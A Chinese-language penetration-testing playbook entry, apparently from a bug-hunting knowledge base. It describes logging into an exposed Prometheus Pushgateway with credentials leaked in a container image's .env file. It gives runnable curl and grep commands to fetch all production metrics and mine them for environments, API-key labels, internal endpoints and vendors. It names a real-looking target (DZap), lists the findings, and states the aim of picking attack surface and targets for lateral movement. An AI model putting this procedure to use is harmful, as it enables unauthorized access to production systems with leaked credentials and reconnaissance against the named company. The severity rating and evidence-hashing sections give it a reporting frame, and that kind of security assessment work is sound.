# 公网 Prometheus Pushgateway 暴露 + 口令随镜像 .env 泄露 → 读取全量生产业务指标

## 一、适用面 / 前置
- 目标形态：Pushgateway 挂在 `http://<IP>/pushgateway/metrics`，nginx 前置做 Basic 鉴权
- 关键组合：**不是口令被猜中**，而是「访问口令明文写在可匿名拉取的私有镜像 `/workspace/.env`（`MONITORING_USERNAME` / `MONITORING_PASSWORD`）」
- 目标 80 端口公网可达
- 必须直连：`curl --noproxy '*'` / `requests(trust_env=False)`。走平台 mitm 代理会得到 502/000 假阴性

## 二、判据三步（1 → 2 差分即成立，3 为排除项）

### 1) 无认证基线
```bash
curl -sS --noproxy '*' -D - -o noauth.body \
  http://<IP>/pushgateway/metrics
# 期望：HTTP/1.1 401，约 581B，Content-Type text/html
#   WWW-Authenticate: Basic realm="Pushgateway - Authentication Required"
#   Server: nginx/<ver>
```
若这里直接 200，说明该面根本无鉴权（另立结论，不走本条目）。

### 2) 用 .env 里的口令取全量指标
```bash
U=$(grep -E '^MONITORING_USERNAME=' .env | cut -d= -f2-)
P=$(grep -E '^MONITORING_PASSWORD=' .env | cut -d= -f2-)
curl -sS --noproxy '*' -u "$U:$P" http://<IP>/pushgateway/metrics -o pgw_metrics.body
wc -c pgw_metrics.body ; head -1 pgw_metrics.body
# 期望：200，500KB 级（本例 550436B），
#   Content-Type: text/plain; version=0.0.4; escaping=underscores
#   首行形如：
#   api_key_request_duration_seconds_bucket{api_key="<label>",endpoint="/v1/quotes/",
#     instance="<svc>-production",job="<svc>-production",method="POST",status_class="2xx",le="0.01"} 0
```

### 3) 差分确认（反证「公共可读」与「统一拦截」）
重复第 1 步，401 必须与首次**逐字节同构**（含同一 `WWW-Authenticate` realm）。
只有 `Authorization` 头的差异决定 200 / 401，才构成完整鉴权差分。

## 三、从指标里能拿到什么（这是本条的价值）
对 4122 行指标做标签聚合即可：

```bash
# 环境（job / instance）分布 —— 判断哪些环境还活着，为横向提供目标
grep -oE 'job="[^"]+"' pgw_metrics.body | sort | uniq -c | sort -rn
# 在役调用方（api_key 标签）—— 与后台 api-key 表可对齐的标识
grep -oE 'api_key="[^"]+"' pgw_metrics.body | sort -u
# 内部端点清单
grep -oE 'endpoint="[^"]+"' pgw_metrics.body | sort | uniq -c | sort -rn
# 供应商 / 路由名单
grep -oE 'provider="[^"]+"' pgw_metrics.body | sort -u
```
典型战果（DZap 实例）：
- 四套环境同时在线：`*-production` / `*-staging` / `*-development` / `*-test`
- 在役 `api_key` 标签：`prodFE`、`stableBridgeFE`、`zapBE`、`byzanlink`
- 9 条内部路由：`/v1/quotes/`、`/v1/config/providers`、`/v1/banner/active`、`/v1/chains/`、`/v1/token/details`、`/v1/token/tokens`、`/v1/token/stables`、`/v1/token/price`、`/v1/user/login`
- 54 家行情/跨链供应商名单（用于测绘业务面与挑选攻击面）
- `origin/referer`、`country`、`asn`、运行时版本（nodejs/go）

用途：精准挑选「哪些端点真的有人用」、判断 staging/dev 存活以便横向、对业务做竞争情报级测绘。

## 四、定级与边界
- medium：指标里无 DSN、无 KMS 资源名、无私钥形态、无后台 token —— 这四类是 high/critical 判据，均未命中
- 阴性核查（务必做，用来收口）：全文 grep 不应出现
  `[0-9]+\.[0-9]+\.[0-9]+\.[0-9]+:[0-9]+`、`*.run.app`、`*.internal`、`mongodb.net`、`mongodb+srv`、`postgres://`、`redis://`、`EPAY`、`CRONKEY`、`private_key`、`KMS`
- 若叠加「可向同一 Pushgateway **写入**伪造指标」的验证，需另立条目（写入会污染生产监控，谨慎）

## 五、失败时的常见原因
| 现象 | 原因 |
|---|---|
| 401 一直 401 | 口令取自旧镜像层（口令会轮换）；重新拉最新镜像层再取 .env |
| 502 / 000 / TLS EOF | 走了代理，必须 `--noproxy '*'` |
| 200 但 body 是 HTML 登录页 | 不是 Pushgateway，是别的面板（看 `WWW-Authenticate` realm 判定） |
| 200 但只有几行 | 打到了 `/metrics` 的 nginx 自身 stub，路径应为 `/pushgateway/metrics` |
| 401 body 长度变化但 realm 相同 | 属正常；判据是「同 realm 的 401 vs 200」而不是字节数 |

## 六、取证落盘
响应体按 `0600` 落盘，记录 sha256 作为完整性凭据：
```bash
sha256sum pgw_metrics.body    # 本例 09f182cc64e7c0b9...
ls -l pgw_metrics.body noauth.body
```